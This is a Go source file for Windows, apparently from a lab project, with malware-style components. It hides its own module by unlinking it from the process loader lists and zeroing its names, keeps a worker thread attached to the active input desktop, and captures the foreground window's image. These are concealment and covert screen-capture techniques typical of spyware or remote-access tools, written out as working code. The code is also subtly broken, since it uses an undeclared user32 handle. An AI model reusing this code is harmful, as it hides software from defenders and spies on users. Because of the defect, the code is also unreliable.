package main

import (
	"os"
	"path/filepath"
	"reflect"
	"runtime"
	"syscall"
	"time"
	"unsafe"
)

var (
	ntdll                         = syscall.NewLazyDLL("ntdll.dll")
	gdi32                         = syscall.NewLazyDLL("gdi32.dll")
	procRtlPcToFileHeader         = ntdll.NewProc("RtlPcToFileHeader")
	procNtQueryInformationProcess = ntdll.NewProc("NtQueryInformationProcess")
	procOpenInputDesktop          = user32.NewProc("OpenInputDesktop")
	procSetThreadDesktop          = user32.NewProc("SetThreadDesktop")
	procCloseDesktop              = user32.NewProc("CloseDesktop")
	procGetUserObjectInformationW = user32.NewProc("GetUserObjectInformationW")
	procGetDC                     = user32.NewProc("GetDC")
	procReleaseDC                 = user32.NewProc("ReleaseDC")
	procPrintWindow               = user32.NewProc("PrintWindow")
	procGetForegroundWindow       = user32.NewProc("GetForegroundWindow")
	procGetWindowRect             = user32.NewProc("GetWindowRect")
	procCreateCompatibleDC        = gdi32.NewProc("CreateCompatibleDC")
	procCreateCompatibleBitmap    = gdi32.NewProc("CreateCompatibleBitmap")
	procSelectObject              = gdi32.NewProc("SelectObject")
	procGetDIBits                 = gdi32.NewProc("GetDIBits")
	procDeleteObject              = gdi32.NewProc("DeleteObject")
	procDeleteDC                  = gdi32.NewProc("DeleteDC")
)

type processBasicInformation struct {
	ExitStatus                   uintptr
	PebBaseAddress               uintptr
	AffinityMask                 uintptr
	BasePriority                 uintptr
	UniqueProcessID              uintptr
	InheritedFromUniqueProcessID uintptr
}

type listEntry struct {
	Flink uintptr
	Blink uintptr
}

func unlinkList(link uintptr) {
	if link == 0 {
		return
	}
	le := (*listEntry)(unsafe.Pointer(link))
	next, prev := le.Flink, le.Blink
	if next == 0 || prev == 0 {
		return
	}
	(*listEntry)(unsafe.Pointer(prev)).Flink = next
	(*listEntry)(unsafe.Pointer(next)).Blink = prev
}

func zeroUnicode(addr uintptr) {
	if addr == 0 {
		return
	}
	buf := *(*uintptr)(unsafe.Pointer(addr + 8))
	length := *(*uint16)(unsafe.Pointer(addr))
	if buf != 0 && length > 0 && length < 4096 {
		for i := uintptr(0); i < uintptr(length); i++ {
			*(*byte)(unsafe.Pointer(buf + i)) = 0
		}
	}
	*(*uint16)(unsafe.Pointer(addr)) = 0
	*(*uint16)(unsafe.Pointer(addr + 2)) = 0
}

func hideOwnModule() {
	runtime.LockOSThread()
	defer runtime.UnlockOSThread()

	probe := "pc3_lab_probe_string"
	hdr := (*reflect.StringHeader)(unsafe.Pointer(&probe))
	if hdr.Data == 0 {
		return
	}
	var base uintptr
	procRtlPcToFileHeader.Call(hdr.Data, uintptr(unsafe.Pointer(&base)))
	if base == 0 {
		return
	}

	var pbi processBasicInformation
	var retLen uintptr
	procNtQueryInformationProcess.Call(
		^uintptr(0), 0,
		uintptr(unsafe.Pointer(&pbi)),
		unsafe.Sizeof(pbi),
		uintptr(unsafe.Pointer(&retLen)),
	)
	if pbi.PebBaseAddress == 0 {
		return
	}
	ldr := *(*uintptr)(unsafe.Pointer(pbi.PebBaseAddress + 0x18))
	if ldr == 0 {
		return
	}

	head := ldr + 0x10
	cur := (*listEntry)(unsafe.Pointer(head)).Flink
	steps := 0
	for cur != 0 && cur != head && steps < 2048 {
		dllBase := *(*uintptr)(unsafe.Pointer(cur + 0x30))
		if dllBase == base {
			unlinkList(cur)        // InLoadOrderLinks
			unlinkList(cur + 0x10) // InMemoryOrderLinks
			unlinkList(cur + 0x20) // InInitializationOrderLinks
			zeroUnicode(cur + 0x48)
			zeroUnicode(cur + 0x58)
			break
		}
		cur = (*listEntry)(unsafe.Pointer(cur)).Flink
		steps++
	}
}

func heartbeatPath() string {
	return filepath.Join(os.Getenv("TEMP"), "pc3", "hb.txt")
}

func writeHeartbeat() {
	p := heartbeatPath()
	os.MkdirAll(filepath.Dir(p), 0755)
	for {
		os.WriteFile(p, []byte(time.Now().Format(time.RFC3339Nano)), 0644)
		time.Sleep(2 * time.Second)
	}
}

func openInputDesktopHandle() uintptr {
	h, _, _ := procOpenInputDesktop.Call(0, 0, 0x10000000)
	if h == 0 {
		h, _, _ = procOpenInputDesktop.Call(0, 0, 0x000F01FF)
	}
	return h
}

func desktopName(h uintptr) string {
	if h == 0 {
		return ""
	}
	var buf [256]uint16
	var needed uint32
	r, _, _ := procGetUserObjectInformationW.Call(
		h, 2,
		uintptr(unsafe.Pointer(&buf[0])),
		uintptr(len(buf)*2),
		uintptr(unsafe.Pointer(&needed)),
	)
	if r == 0 {
		return ""
	}
	return syscall.UTF16ToString(buf[:])
}

type inputAction func()

func inputWorkerLoop(ch chan inputAction, stop chan struct{}) {
	runtime.LockOSThread()
	defer runtime.UnlockOSThread()

	var curName string
	tryAttach := func() {
		h := openInputDesktopHandle()
		if h == 0 {
			return
		}
		name := desktopName(h)
		if name != "" && name != curName {
			r, _, _ := procSetThreadDesktop.Call(h)
			if r != 0 {
				curName = name
			}
		}
		procCloseDesktop.Call(h)
	}
	tryAttach()

	ticker := time.NewTicker(1500 * time.Millisecond)
	for {
		select {
		case <-stop:
			return
		case <-ticker.C:
			tryAttach()
		case a := <-ch:
			tryAttach()
			a()
		}
	}
}

type rect struct {
	Left, Top, Right, Bottom int32
}

type bitmapInfoHeader struct {
	BiSize          uint32
	BiWidth         int32
	BiHeight        int32
	BiPlanes        uint16
	BiBitCount      uint16
	BiCompression   uint32
	BiSizeImage     uint32
	BiXPelsPerMeter int32
	BiYPelsPerMeter int32
	BiClrUsed       uint32
	BiClrImportant  uint32
}

func captureForegroundWindowBGRA() ([]byte, int, int, int, int, bool) {
	hwnd, _, _ := procGetForegroundWindow.Call()
	if hwnd == 0 {
		return nil, 0, 0, 0, 0, false
	}
	var rc rect
	procGetWindowRect.Call(hwnd, uintptr(unsafe.Pointer(&rc)))
	w := int(rc.Right - rc.Left)
	h := int(rc.Bottom - rc.Top)
	if w <= 0 || h <= 0 || w > 8192 || h > 8192 {
		return nil, 0, 0, 0, 0, false
	}
	hdcScreen, _, _ := procGetDC.Call(0)
	if hdcScreen == 0 {
		return nil, 0, 0, 0, 0, false
	}
	defer procReleaseDC.Call(0, hdcScreen)

	hdcMem, _, _ := procCreateCompatibleDC.Call(hdcScreen)
	if hdcMem == 0 {
		return nil, 0, 0, 0, 0, false
	}
	defer procDeleteDC.Call(hdcMem)

	hbm, _, _ := procCreateCompatibleBitmap.Call(hdcScreen, uintptr(w), uintptr(h))
	if hbm == 0 {
		return nil, 0, 0, 0, 0, false
	}
	defer procDeleteObject.Call(hbm)

	procSelectObject.Call(hdcMem, hbm)
	r, _, _ := procPrintWindow.Call(hwnd, hdcMem, 2)
	if r == 0 {
		return nil, 0, 0, 0, 0, false
	}

	var bi bitmapInfoHeader
	bi.BiSize = uint32(unsafe.Sizeof(bi))
	bi.BiWidth = int32(w)
	bi.BiHeight = -int32(h)
	bi.BiPlanes = 1
	bi.BiBitCount = 32

	buf := make([]byte, w*h*4)
	procGetDIBits.Call(hdcMem, hbm, 0, uintptr(h),
		uintptr(unsafe.Pointer(&buf[0])),
		uintptr(unsafe.Pointer(&bi)),
		0)

	return buf, w, h, int(rc.Left), int(rc.Top), true
}
